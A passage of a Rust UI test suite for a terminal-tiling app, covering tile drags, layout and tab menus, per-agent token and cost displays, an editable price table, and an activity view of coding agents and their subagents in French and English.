    h.state_mut().dispatch(vec![Event::NewCardAt(tcanvas::features::tiles::Place::Ask)]);
    steps(&mut h, 3);
    assert!(h.state().cards.asking_place());
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(!h.state().cards.asking_place(), "the zones are gone");
    assert_eq!(h.state().world.replying_to.as_deref(), Some(near.as_str()), "the reply is still open");
    assert_eq!(draft(&h, &near).as_deref(), Some("draft"));
}

#[test]
fn escape_cancels_a_tile_drag_and_leaves_the_reply_open() {
    let dir = temp_dir("fix-escape-drag-reply");
    let mut h = harness(&dir);
    let (shell, _, near) = reply_scene(&mut h);
    open_reply(&mut h, "shop");
    steps(&mut h, 40);
    let from = b2a_title(&h, &shell);
    let to = screen_of(&h, &near).center();
    h.drag_at(from);
    h.step();
    for k in 1..=6 {
        h.hover_at(from + (to - from) * (k as f32 / 6.0));
        h.step();
    }
    assert!(h.state().cards.dragging_tile().is_some(), "dragging");
    let before = h.state().world.projects.iter().map(|p| p.tiles.clone()).collect::<Vec<_>>();
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    assert!(h.state().cards.dragging_tile().is_none(), "the drag is given up");
    h.drop_at(to);
    steps(&mut h, 2);
    assert_eq!(h.state().world.projects.iter().map(|p| p.tiles.clone()).collect::<Vec<_>>(), before, "nothing moved");
    assert_eq!(h.state().world.replying_to.as_deref(), Some(near.as_str()), "the reply is still open");
}

#[test]
fn the_layout_menu_with_one_terminal_still_opens_the_settings() {
    let dir = temp_dir("fix-layout-one");
    let mut h = harness(&dir);
    b2a_scene(&mut h, &["api"]);
    assert!(!disabled(&h.get_by_label("Disposition des terminaux")), "the button works");
    h.get_by_label("Disposition des terminaux").click();
    steps(&mut h, 3);
    assert!(disabled(&h.get_by_label("Égaliser toutes les tailles")));
    h.get_by_label("Réglages de disposition…").click();
    steps(&mut h, 3);
    assert!(h.state().settings_open());
}

#[test]
fn even_all_sizes_from_full_screen_goes_back_to_the_layout() {
    let dir = temp_dir("fix-even-full");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api", "web"]);
    h.state_mut().dispatch(vec![Event::ToggleFullScreen(ids[0].clone())]);
    steps(&mut h, 2);
    h.get_by_label("Disposition des terminaux").click();
    steps(&mut h, 3);
    h.get_by_label("Égaliser toutes les tailles").click();
    steps(&mut h, 3);
    let tiles = b2b_tiles(&h, &project);
    assert_eq!(tiles.full_screen, None, "the change is in sight");
    assert!(matches!(tiles.root, Some(tcanvas::features::tiles::Node::Split { ratio, .. }) if ratio == 0.5));
}

#[test]
fn a_right_click_on_a_hidden_tab_opens_its_terminal_menu() {
    let dir = temp_dir("fix-tab-menu");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api"]);
    let a = ids[0].clone();
    arrow_menu(&mut h);
    h.get_by_label("Nouvel onglet dans l'actif").click();
    steps(&mut h, 3);
    let b = h.state().world.focused.clone().unwrap();
    h.state_mut().dispatch(vec![Event::RenameCard(b.clone(), Some("web".into()))]);
    steps(&mut h, 2);
    let tab = widget_rect(&h, "Onglet api");
    right_click_at(&mut h, tab.center());
    h.get_by_label("Texte plus grand").click();
    steps(&mut h, 3);
    let tiles = b2b_tiles(&h, &project);
    assert_eq!((tiles.text_size(&a), tiles.text_size(&b)), (110, 100), "the hidden tab's terminal");
    assert!(tiles.shows(&b), "the shown tab stays in front");
}

#[test]
fn a_right_click_on_more_tabs_opens_the_shown_terminal_menu() {
    let dir = temp_dir("fix-more-menu");
    let mut h = harness(&dir);
    let (project, ids) = b2b_scene(&mut h, &["api"]);
    h.set_size(Vec2::new(700.0, 800.0));
    steps(&mut h, 2);
    let mut shown = ids[0].clone();
    for k in 0..10 {
        arrow_menu(&mut h);
        h.get_by_label("Nouvel onglet dans l'actif").click();
        steps(&mut h, 3);
        shown = h.state().world.focused.clone().unwrap();
        h.state_mut().dispatch(vec![Event::RenameCard(shown.clone(), Some(format!("a-rather-long-terminal-name-{k}")))]);
        steps(&mut h, 2);
    }
    let more = h.query_by_label_contains("autres onglets à côté de").expect("some tabs behind +N").rect();
    right_click_at(&mut h, more.center());
    h.get_by_label("Texte plus grand").click();
    steps(&mut h, 3);
    assert_eq!(b2b_tiles(&h, &project).text_size(&shown), 110, "the shown terminal's menu");
}

#[test]
fn the_text_size_shows_however_long_the_tab_names_are() {
    let dir = temp_dir("fix-size-chip");
    let mut h = harness(&dir);
    let (_, ids) = b2b_scene(&mut h, &["api"]);
    h.set_size(Vec2::new(900.0, 800.0));
    steps(&mut h, 2);
    h.state_mut().dispatch(vec![Event::RenameCard(ids[0].clone(), Some("a-terminal-name-so-long-that-it-would-take-the-whole-title-bar-by-itself".into()))]);
    let mut shown = ids[0].clone();
    for k in 0..3 {
        arrow_menu(&mut h);
        h.get_by_label("Nouvel onglet dans l'actif").click();
        steps(&mut h, 3);
        shown = h.state().world.focused.clone().unwrap();
        h.state_mut().dispatch(vec![Event::RenameCard(shown.clone(), Some(format!("another-very-long-terminal-name-for-tab-{k}")))]);
        steps(&mut h, 2);
    }
    h.state_mut().dispatch(vec![Event::TextSize(shown.clone(), tcanvas::features::tiles::TextChange::Larger)]);
    steps(&mut h, 3);
    let chip = h.query_by_label("Taille du texte 110 %").expect("the size shows").rect();
    let card = screen_of(&h, &shown);
    assert!(card.contains_rect(chip) && chip.max.y <= card.min.y + tcanvas::features::terminal_card::TITLE_H, "in the title bar: {chip:?} {card:?}");
    let full = widget_rect(&h, "Plein écran another-very-long-terminal-name-for-tab-2");
    assert!(chip.max.x <= full.min.x, "left of the buttons");
}

/// A card whose session's coding agent used `input` tokens of `model`.
fn card_with_usage(h: &mut Harness<'_, App>, name: &str, model: &str, input: u64) -> String {
    let id = add_card(h, name, Pos2::ZERO);
    let session = h.state().world.card(&id).unwrap().session();
    let tokens = protocol::Tokens { input, output: input / 10, cache_read: input * 4, cache_write: 0 };
    let usage = protocol::SessionUsage {
        session,
        source: protocol::UsageSource::ClaudeCode,
        agent_session: format!("s-{name}"),
        model: Some(model.into()),
        conversation: vec![protocol::ModelTokens { model: model.into(), tokens }],
        task: None,
        task_since_ms: None,
        subagents: vec![],
        recent: vec![],
    };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Usage(Box::new(usage)))]);
    steps(h, 2);
    id
}

// --- The activity view ---

/// A terminal of the open project ("terminals") that runs Claude Code, at work, and what it does.
fn agent_at_work(h: &mut Harness<'_, App>) -> String {
    use tcanvas::features::activity::graph::{ActivityInput, Target};
    let id = card_with_prompt(h, "Add the taxes to the PDF total");
    h.state_mut().activity.feed(ActivityInput::Tool {
        delegated: None,
        failed: false,
        subagent_kind: None,
        card: id.clone(),
        subagent: None,
        tool: "Edit".into(),
        target: Target::File("src/invoice/pdf.rs".into()),
    });
    h.state_mut().activity.feed(ActivityInput::SubagentStarted { card: id.clone(), id: "a7".into(), kind: "Explore".into() });
    id
}

#[test]
fn a_card_shows_its_model_and_cost_and_the_header_its_projects_total() {
    let dir = temp_dir("usage");
    let mut h = harness(&dir);
    let api = card_with_usage(&mut h, "api", "claude-opus-5-5", 1_000_000);
    card_with_usage(&mut h, "web", "claude-sonnet-5-5", 2_000_000);
    steps(&mut h, 2);
    // 1M input at $4, 100k output at $20, 4M cache reads at $0.20: $6.80.
    let chip = h.get_by_label("Utilisation de l'agent de code : Opus 5.5, 5,1 M jetons, ~6,80 $ (estimation au prix de l'API)").rect();
    let card = screen_of(&h, &api);
    assert!(card.contains_rect(chip) && chip.max.y <= card.min.y + 29.0, "in the title bar: {chip:?} {card:?}");
    // Its hover text gives every figure and says it is an estimate.
    h.hover_at(chip.center());
    steps(&mut h, 60);
    assert!(h.query_by_label_contains("Estimation au prix de l'API").is_some());
    // The project: both cards ($6.80 + 2M at $2, 200k at $10, 8M at $0.10 = $6.80 + $6.80).
    let total = h.get_by_label("Utilisation du projet : 15 M jetons, ~13,60 $ (estimation au prix de l'API)").rect();
    assert!(total.max.y <= 52.0 + 1.0, "in the header: {total:?}");
    h.hover_at(total.center());
    steps(&mut h, 60);
    assert!(h.query_by_label_contains("Les terminaux de ce projet").is_some(), "the project's hover says what it adds up");

    // Changed prices apply at once.
    let mut settings = h.state().world.settings.clone();
    settings.prices = tcanvas::features::settings::PriceTable(vec![tcanvas::features::settings::PriceRow::new("opus", 1.0, 0.0, 0.0, 0.0)]);
    h.state_mut().dispatch(vec![Event::SetSettings(settings)]);
    steps(&mut h, 2);
    assert!(h.query_by_label_contains("Opus 5.5, 5,1 M jetons, ~1,00 $").is_some());
    assert!(h.query_by_label_contains("Utilisation du projet : 15 M jetons, ~1,00 $+").is_some(), "Sonnet has no price now: the total says it is more");

    // The terminal goes: its numbers too.
    let session = h.state().world.card(&api).unwrap().session();
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Gone { session })]);
    steps(&mut h, 2);
    assert!(h.query_by_label_contains("Opus 5.5").is_none());
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn a_narrow_title_bar_shows_the_cost_alone_then_nothing() {
    let dir = temp_dir("usage-narrow");
    let mut h = harness(&dir);
    let id = card_with_usage(&mut h, "api", "claude-opus-5-5", 1_000_000);
    add_card(&mut h, "web", Pos2::ZERO);
    let project = h.state().world.card(&id).unwrap().project.clone().unwrap();
    let mut seen = Vec::new();
    for ratio in [0.5, 0.3, 0.15] {
        h.state_mut().world.tiles_mut(&project).unwrap().set_ratio(&[], ratio);
        steps(&mut h, 2);
        let node = h.query_by_label_contains("Utilisation de l'agent de code");
        if let Some(node) = &node {
            assert!(screen_of(&h, &id).contains_rect(node.rect()), "inside its card at {ratio}");
        }
        seen.push(node.is_some());
    }
    assert_eq!(seen, [true, true, false], "shown while the tabs keep a name");
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn usage_in_english() {
    let dir = temp_dir("usage-en");
    let mut h = harness_in(&dir, Lang::En);
    card_with_usage(&mut h, "api", "claude-opus-5-5", 1_000_000);
    assert!(h.query_by_label("Coding agent usage: Opus 5.5, 5.1M tokens, ~$6.80 (API-equivalent estimate)").is_some());
    assert!(h.query_by_label("Project usage: 5.1M tokens, ~$6.80 (API-equivalent estimate)").is_some());
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn the_price_table_is_edited_in_the_settings() {
    use tcanvas::features::settings::{PriceTable, Section};
    let dir = temp_dir("usage-prices");
    let mut h = harness(&dir);
    h.state_mut().dispatch(vec![Event::OpenSettings(Section::Costs)]);
    steps(&mut h, 3);
    let rows = PriceTable::default().0.len();
    h.get_by_label("Ajouter un modèle").click();
    // Scrolled to, smoothly.
    steps(&mut h, 40);
    assert!(h.query_by_label(&format!("Retirer la rangée {}", rows + 1)).is_some(), "a row without a pattern is named by its place");
    // A row without its pattern stays in the window, not in the settings.
    assert_eq!(h.state().world.settings.prices.0.len(), rows);
    // The new row's pattern field has the keyboard.
    let field = h.get_all_by_role(egui::accesskit::Role::TextInput).last().expect("the new row's field").rect();
    assert!(h.ctx.content_rect().contains_rect(field), "in view: {field:?}");
    h.get_all_by_role(egui::accesskit::Role::TextInput).last().unwrap().type_text("llama");
    steps(&mut h, 3);
    let prices = &h.state().world.settings.prices;
    assert_eq!((prices.0.len(), prices.0.last().unwrap().pattern.as_str()), (rows + 1, "llama"));
    h.get_by_label("Retirer les prix de llama").click();
    steps(&mut h, 3);
    assert!(h.state().world.settings.prices.is_default());
    h.get_by_label("Retirer les prix de gpt-5").click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.settings.prices.0.len(), rows - 1);
    h.state_mut().save_now();
    let saved: serde_json::Value = serde_json::from_str(&std::fs::read_to_string(dir.join("layout.json")).unwrap()).unwrap();
    assert_eq!(saved["settings"]["prices"].as_array().map(Vec::len), Some(rows - 1), "a changed table is saved");
    h.get_by_label("Revenir aux prix par défaut").click();
    steps(&mut h, 3);
    assert!(h.state().world.settings.prices.is_default());
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn the_projects_usage_gives_way_in_a_crowded_header_and_never_overlaps() {
    for lang in [Lang::Fr, Lang::En] {
        let dir = temp_dir(&format!("usage-header-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        let (name, main) = crowded_header(&mut h);
        let session = h.state().world.card(&main).unwrap().session();
        let model = "claude-opus-5-5".to_string();
        let tokens = protocol::Tokens { input: 123_456_789, output: 9_876_543, cache_read: 987_654_321, cache_write: 12_345_678 };
        let usage = protocol::SessionUsage {
            session,
            source: protocol::UsageSource::ClaudeCode,
            agent_session: "s-crowded".into(),
            model: Some(model.clone()),
            conversation: vec![protocol::ModelTokens { model, tokens }],
            task: None,
            task_since_ms: None,
            subagents: vec![],
            recent: vec![],
        };
        h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Usage(Box::new(usage)))]);
        let prefix = if lang == Lang::Fr { "Utilisation du projet" } else { "Project usage" };
        let mut widths = Vec::new();
        for (width, expanded) in [(2400.0, false), (1480.0, false), (1200.0, false), (1000.0, false), (900.0, false), (900.0, true), (640.0, false), (640.0, true)] {
            h.set_size(Vec2::new(width, 700.0));
            steps(&mut h, 3);
            if expanded {
                h.get_by_label(i18n::t().expand_rail).click();
                steps(&mut h, 3);
            }
            let buttons = header_buttons(&h);
            let total = h.query_by_label_contains(prefix).map(|n| n.rect());
            let what = format!("{lang:?} {width} {expanded}: {total:?} {buttons:?}");
            if let Some(total) = total {
                assert!(header_rect(&h).expand(0.5).contains_rect(total), "inside the header: {what}");
                assert!(buttons.iter().all(|(_, r)| !r.shrink(0.5).intersects(total)), "over no button: {what}");
            }
            // What never goes from the header is still there.
            let has = |part: &str| buttons.iter().any(|(n, _)| n.starts_with(part));
            let t = i18n::t();
            for part in [&project_title(&name), &project_menu(&name), t.new_terminal_button] {
                assert!(has(part), "{part}: {what}");
            }
            widths.push(total.map_or(0.0, |r| r.width()));
            if expanded {
                h.get_by_label(i18n::t().collapse_rail).click();
                steps(&mut h, 3);
            }
        }
        assert!(widths[0] > 0.0, "shown in a wide window: {widths:?}");
        let collapsed: Vec<f32> = [0, 1, 2, 3, 4, 6].iter().map(|i| widths[*i]).collect();
        assert!(collapsed.windows(2).all(|w| w[0] >= w[1]), "it only gives way as the window narrows: {widths:?}");
        // Between whole and gone, a width shows the cost alone.
        let mut sizes = Vec::new();
        for width in (1480..=2400).rev().step_by(20) {
            h.set_size(Vec2::new(width as f32, 700.0));
            steps(&mut h, 3);
            let size = h.query_by_label_contains(prefix).map_or(0.0, |n| n.rect().width());
            if sizes.last() != Some(&size) {
                sizes.push(size);
            }
        }
        assert!(sizes.len() == 3 && sizes[0] > sizes[1] && sizes[1] > 0.0 && sizes[2] == 0.0, "whole, the cost alone, gone: {sizes:?}");
        let _ = std::fs::remove_dir_all(&dir);
    }
}

#[test]
fn a_narrow_title_bar_in_english_shows_the_cost_alone_then_nothing() {
    let dir = temp_dir("usage-narrow-en");
    let mut h = harness_in(&dir, Lang::En);
    let id = card_with_usage(&mut h, "api", "claude-opus-5-5", 1_000_000);
    add_card(&mut h, "web", Pos2::ZERO);
    let project = h.state().world.card(&id).unwrap().project.clone().unwrap();
    let mut seen = Vec::new();
    for ratio in [0.5, 0.3, 0.15] {
        h.state_mut().world.tiles_mut(&project).unwrap().set_ratio(&[], ratio);
        steps(&mut h, 2);
        let node = h.query_by_label("Coding agent usage: Opus 5.5, 5.1M tokens, ~$6.80 (API-equivalent estimate)").map(|n| n.rect());
        if let Some(chip) = node {
            let card = screen_of(&h, &id);
            assert!(card.contains_rect(chip), "inside its card at {ratio}");
            let full = widget_rect(&h, "Full screen api");
            assert!(chip.max.x <= full.min.x, "left of the buttons at {ratio}");
        }
        seen.push(node.map(|r| r.width()));
    }
    assert!(seen[0].is_some() && seen[2].is_none(), "{seen:?}");
    if let (Some(wide), Some(narrow)) = (seen[0], seen[1]) {
        assert!(narrow < wide, "the cost alone is narrower: {seen:?}");
    }
    // In a narrow window too, the a11y name says everything, whatever the chip shows.
    h.set_size(Vec2::new(640.0, 700.0));
    h.state_mut().world.tiles_mut(&project).unwrap().set_ratio(&[], 0.5);
    steps(&mut h, 3);
    if let Some(chip) = h.query_by_label_contains("Coding agent usage").map(|n| n.rect()) {
        assert!(screen_of(&h, &id).contains_rect(chip));
    }
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn the_activity_view_opens_with_its_shortcut_and_from_the_rail() {
    let dir = temp_dir("activity-open");
    let mut h = harness(&dir);
    let id = agent_at_work(&mut h);
    h.state_mut().dispatch(vec![Event::FocusCard(id.clone())]);
    steps(&mut h, 2);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert!(h.state().world.activity_open);
    assert_eq!(h.state().world.focused, None, "nothing is typed in a terminal out of sight");
    assert!(h.state().world.card(&id).unwrap().screen.is_none(), "no terminal drawn");
    assert!(h.query_by_label("Retour aux tuiles").is_some());
    h.event(egui::Event::Text("abc".into()));
    steps(&mut h, 2);
    // Escape: no agent selected, the view closes and the terminal gets the keyboard back.
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(!h.state().world.activity_open);
    assert_eq!(h.state().world.focused.as_deref(), Some(id.as_str()), "the keyboard is back");
    assert!(h.state().world.card(&id).unwrap().screen.is_some(), "the tiles are back");

    h.get_by_label("Activité").click();
    steps(&mut h, 3);
    assert!(h.state().world.activity_open, "from the rail");
    h.get_by_label("Retour aux tuiles").click();
    steps(&mut h, 3);
    assert!(!h.state().world.activity_open);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert!(!h.state().world.activity_open, "the shortcut closes it too");
}

#[test]
fn an_agent_of_the_activity_view_is_selected_then_leads_to_its_terminal() {
    let dir = temp_dir("activity-select");
    let mut h = harness(&dir);
    let id = agent_at_work(&mut h);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 10);
    let name = "Agent Claude Code, terminals, au travail : Edit pdf.rs";
    assert!(h.query_by_label("Sous-agent Explore de Claude Code, terminals").is_some(), "its subagent");
    assert!(h.query_by_label("Aller à son terminal").is_none(), "nothing selected yet");
    h.get_by_label(name).click();
    steps(&mut h, 3);
    assert_eq!(h.state().activity.selected().and_then(|k| k.card()), Some(id.as_str()));
    assert!(h.query_by_label("Aller à son terminal").is_some(), "its details");
    assert!(h.query_by_label_contains("Add the taxes to the PDF total").is_some(), "its prompt");
    // Escape closes the details first, then the view.
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(h.state().activity.selected().is_none() && h.state().world.activity_open);
    // Past the double click's delay: the next click is a click of its own.
    steps(&mut h, 30);
    h.get_by_label(name).click();
    steps(&mut h, 3);
    assert!(h.state().world.activity_open, "a click, not a double click");
    h.get_by_label("Aller à son terminal").click();
    steps(&mut h, 5);
    assert!(!h.state().world.activity_open, "going to a terminal closes the view");
    assert_eq!(h.state().world.focused.as_deref(), Some(id.as_str()));
}

#[test]
fn a_double_click_on_an_agent_of_the_activity_view_goes_to_its_terminal() {
    let dir = temp_dir("activity-double");
    let mut h = harness(&dir);
    let id = agent_at_work(&mut h);
    // Still: the node stays where it is laid out.
    let mut settings = h.state().world.settings.clone();
    settings.animate_activity = false;
    h.state_mut().dispatch(vec![Event::SetSettings(settings), Event::ToggleActivity]);
    steps(&mut h, 5);
    let p = h.get_by_label_contains("Agent Claude Code").rect().center();
    for _ in 0..2 {
        h.drag_at(p);
        h.step();
        h.drop_at(p);
        h.step();
    }
    steps(&mut h, 3);
    assert!(!h.state().world.activity_open);
    assert_eq!(h.state().world.focused.as_deref(), Some(id.as_str()));
}

#[test]
fn the_activity_view_in_english() {
    let dir = temp_dir("activity-en");
    let mut h = harness_in(&dir, Lang::En);
    agent_at_work(&mut h);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 5);
    assert!(h.query_by_label("Claude Code agent, terminals, running: Edit pdf.rs").is_some());
    assert!(h.query_by_label("Explore subagent of Claude Code, terminals").is_some());
    assert!(h.query_by_label("Back to tiles").is_some());
    h.get_by_label("Claude Code agent, terminals, running: Edit pdf.rs").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Go to its terminal").is_some() && h.query_by_label("Open project").is_some());
}

/// The token counts of `agent_at_work`'s card: this task 1.5M input tokens of Opus 5.5 ($4 per
/// million), a third of it by its subagent `a7`, a request just now; today 2M in its terminal, 0.25M
/// in a closed one of its folder, 0.25M elsewhere.
fn agent_usage(h: &mut Harness<'_, App>, id: &str) {
    let session = h.state().world.card(id).unwrap().session();
    let opus = |input: u64| vec![protocol::ModelTokens { model: "claude-opus-5-5".into(), tokens: protocol::Tokens { input, ..Default::default() } }];
    let now_ms = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_millis() as u64;
    let usage = protocol::SessionUsage {
        session: session.clone(),
        source: protocol::UsageSource::ClaudeCode,
        agent_session: "4f1c".into(),
        model: Some("claude-opus-5-5".into()),
        conversation: opus(2_000_000),
        task: Some(opus(1_500_000)),
        task_since_ms: Some(now_ms - 60_000),
        subagents: vec![protocol::SubagentUsage { id: "a7".into(), agent_type: Some("Explore".into()), model: None, total: opus(500_000), task: opus(500_000), last_at_ms: now_ms }],
        recent: vec![protocol::ModelRequest { at_ms: now_ms, model: "claude-opus-5-5".into(), subagent: None, tokens: protocol::Tokens { input: 30_000, ..Default::default() } }],
    };
    let day = |session: &str, cwd: Option<&str>, input| protocol::DayUsage { session: session.into(), source: protocol::UsageSource::ClaudeCode, cwd: cwd.map(String::from), tokens: opus(input) };
    let today = AgentEvent::UsageToday {
        day: "2026-12-19".into(),
        since_ms: now_ms - 3_600_000,
        sessions: vec![day(&session, None, 2_000_000), day("tc_closed", Some("/home/me/api/src"), 250_000), day("", Some("/srv/elsewhere"), 250_000)],
    };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Usage(Box::new(usage))), Event::Agent(today)]);
}

#[test]
fn the_activity_view_shows_todays_tokens_and_cost_and_the_tasks() {
    let dir = temp_dir("activity-usage");
    let mut h = harness(&dir);
    let id = agent_at_work(&mut h);
    agent_usage(&mut h, &id);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 5);
    let book = h.state().activity.usage();
    assert_eq!(book.agents[&id].task.input, 1_000_000, "the agent's own part of the task");
    // Today: every session, closed ones included; its line of the last minute.
    assert!(h.query_by_label("AUJOURD'HUI").is_some());
    assert!(h.query_by_label("10,00 $").is_some(), "today's cost");
    assert!(h.query_by_label("2,5M jetons").is_some(), "today's tokens");
    assert!(h.query_by_label("Jetons de la dernière minute").is_some());
    assert!(h.query_by_label("30k jetons / min").is_some());
    // By project: the closed terminal of its folder counts in it, not the one elsewhere.
    assert!(h.query_by_label("9,00 $").is_some(), "the project's cost today");
    // Selected: the task with its subagents, and the subagent's own cost.
    h.get_by_label_contains("Agent Claude Code, terminals").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Cette tâche").is_some());
    assert!(h.query_by_label("6,00 $").is_some(), "this task, its subagent included");
    assert!(h.query_by_label("dont 2,00 $ en sous-agents").is_some());
    assert!(h.query_by_label("2,00 $").is_some(), "the live subagent's cost");
    assert_eq!(h.state().activity.usage().agents[&id].subagents["a7"].cost, Some(2.0));
    assert!(h.query_by_label_contains("Opus 5.5").is_some(), "its model");
    // New prices apply to the open view at once.
    let mut settings = h.state().world.settings.clone();
    settings.prices = tcanvas::features::settings::PriceTable(vec![tcanvas::features::settings::PriceRow::new("opus", 1.0, 0.0, 0.0, 0.0)]);
    h.state_mut().dispatch(vec![Event::SetSettings(settings)]);
    steps(&mut h, 3);
    assert!(h.query_by_label("1,50 $").is_some(), "this task at the new price");
    assert!(h.query_by_label("2,50 $").is_some(), "today at the new price");
}

#[test]
fn the_activity_view_takes_the_events_of_today_from_the_agents_midnight() {
    use protocol::ActivityKind;
    let dir = temp_dir("activity-midnight");
    let mut h = harness(&dir);
    let id = card_with_prompt(&mut h, "Fix the PDF");
    let session = h.state().world.card(&id).unwrap().session();
    activity_hello(&mut h, true);
    // Midnight was an hour ago, by the agent's clock.
    let now = unix_ms();
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::UsageToday { day: "2026-12-19".into(), since_ms: now - 3_600_000, sessions: vec![] })]);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    let started = |at: u64, id: &str| protocol::ActivityEvent { subagent: Some(id.into()), subagent_type: Some("Explore".into()), ..journal_event(at, ActivityKind::SubagentStart) };
    // Two hours ago is yesterday, though within twelve hours; ten minutes ago is today.
    send_activity(&mut h, &session, vec![started(now - 2 * 3_600_000, "yesterday"), started(now - 600_000, "today")]);
    assert_eq!(h.state().activity.graph().running_subagents(), 1, "only today's");
}

#[test]
fn the_activity_views_tokens_in_english() {
    let dir = temp_dir("activity-usage-en");
    let mut h = harness_in(&dir, Lang::En);
    let id = agent_at_work(&mut h);
    agent_usage(&mut h, &id);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 5);
    assert!(h.query_by_label("$10.00").is_some() && h.query_by_label("2.5M tokens").is_some());
    assert!(h.query_by_label("Tokens over the last minute").is_some());
    h.get_by_label_contains("Claude Code agent, terminals").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("incl. $2.00 in subagents").is_some());
}

/// A model the price table does not know: tokens without any cost, in both languages.
#[test]
fn a_model_without_a_price_shows_its_tokens_and_no_cost_in_the_activity_view() {
    for (lang, today, tokens) in [(Lang::Fr, "AUJOURD'HUI", "2,5M jetons"), (Lang::En, "TODAY", "2.5M tokens")] {
        let dir = temp_dir(&format!("activity-no-price-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        let mut settings = h.state().world.settings.clone();
        settings.prices = tcanvas::features::settings::PriceTable(vec![tcanvas::features::settings::PriceRow::new("gpt", 1.0, 0.0, 0.0, 0.0)]);
        h.state_mut().dispatch(vec![Event::SetSettings(settings)]);
        let id = agent_at_work(&mut h);
        agent_usage(&mut h, &id);
        ctrl_shift(&h, Key::A);
        steps(&mut h, 5);
        assert!(h.query_by_label(today).is_some(), "{lang:?}");
        assert!(h.query_by_label(tokens).is_some(), "{lang:?}: the tokens still count");
        assert!(h.query_by_label_contains("$").is_none(), "{lang:?}: no cost anywhere");
        assert_eq!(h.state().activity.usage().agents[&id].task.cost, None);
        let _ = std::fs::remove_dir_all(dir);
    }
}

/// A subagent doing something with a long text, in a narrow column: its cost keeps its room and
/// stays on screen, the action is cut short.
#[test]
fn a_subagents_long_action_never_pushes_its_cost_out_of_the_column() {
    use tcanvas::features::activity::graph::{ActivityInput, Target};
    for lang in [Lang::Fr, Lang::En] {
        let dir = temp_dir(&format!("activity-long-action-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        let id = agent_at_work(&mut h);
        let line = format!("cargo test --workspace {}", "--features very-long-feature-name ".repeat(12));
        h.state_mut().activity.feed(ActivityInput::Tool {
            delegated: None,
            failed: false,
            subagent_kind: Some("Explore".into()),
            card: id.clone(),
            subagent: Some("a7".into()),
            tool: "Bash".into(),
            target: Target::Command(line),
        });
        agent_usage(&mut h, &id);
        for width in [1440.0, 900.0] {
            h.set_size(Vec2::new(width, 800.0));
            steps(&mut h, 3);
            if !h.state().world.activity_open {
                ctrl_shift(&h, Key::A);
                steps(&mut h, 5);
            }
            if h.state().activity.selected().is_none() {
                h.get_by_label_contains(if lang == Lang::Fr { "Agent Claude Code, terminals" } else { "Claude Code agent, terminals" }).click();
                steps(&mut h, 3);
            }
            let cost = if lang == Lang::Fr { "2,00 $" } else { "$2.00" };
            let r = widget_rect(&h, cost);
            assert!(r.max.x <= width + 0.5 && r.min.x >= 0.0 && r.width() > 1.0, "{lang:?} {width}: the subagent's cost on screen, {r:?}");
        }
        let _ = std::fs::remove_dir_all(dir);
    }
}

/// The agent starts again (an update): what it counted goes until it counts again, and the hub's
/// cost with it.
#[test]
fn a_new_agent_clears_the_activity_views_tokens_until_it_counts_again() {
    let dir = temp_dir("activity-usage-hello");
    let mut h = harness(&dir);
    let id = agent_at_work(&mut h);
    agent_usage(&mut h, &id);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 5);
    assert!(h.query_by_label("AUJOURD'HUI").is_some());
    activity_hello(&mut h, true);
    steps(&mut h, 3);
    assert!(h.query_by_label("AUJOURD'HUI").is_none(), "no counts from the new agent yet");
    assert!(h.state().activity.usage().is_empty());
    agent_usage(&mut h, &id);
    steps(&mut h, 3);
    assert!(h.query_by_label("10,00 $").is_some(), "counted again");
}

// --- The activity view: edges, other states of the app, many agents ---

/// A terminal of `project` that runs Claude Code, with this status.
fn agent_in(h: &mut Harness<'_, App>, project: &str, name: &str, status: TermStatus) -> String {
    let mut card = Card::new(Some(format!("/home/me/{name}")));
    card.name = Some(name.into());
    card.project = Some(project.into());
    let id = card.id.clone();
    h.state_mut().world.add_card(card);
    let session = h.state().world.card(&id).unwrap().session();
    let info = SessionInfo {
        session,
        status,
        command: Some("claude".into()),
        cwd: Some(format!("/home/me/{name}")),
        last_exit: None,
        last_duration_secs: None,
        tail: vec![],
        agent_session_id: None,
        agent_transcript: None,
        last_prompt: Some(format!("Work on {name}")),
        agent_prompt_mark: None,
        agent_turn_mark: None,
        agent_prompt_head: None,
        agent_turn_head: None,
        waiting_for: None,
        background: false,
        message_to: None,
    };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Session(info))]);
    id
}

/// Six projects, thirty agents at work, two subagents each, forty files touched: a busy day.
fn busy_day(h: &mut Harness<'_, App>) -> Vec<String> {
    use tcanvas::features::activity::graph::{ActivityInput, Target};
    for p in 0..6 {
        add_project(h, &format!("project-{p}"), Rect::from_min_size(pos2(0.0, p as f32 * 4000.0), Vec2::new(1400.0, 500.0)));
    }
    let ids: Vec<String> = (0..30).map(|c| agent_in(h, &format!("p-project-{}", c % 6), &format!("agent-{c}"), TermStatus::Running)).collect();
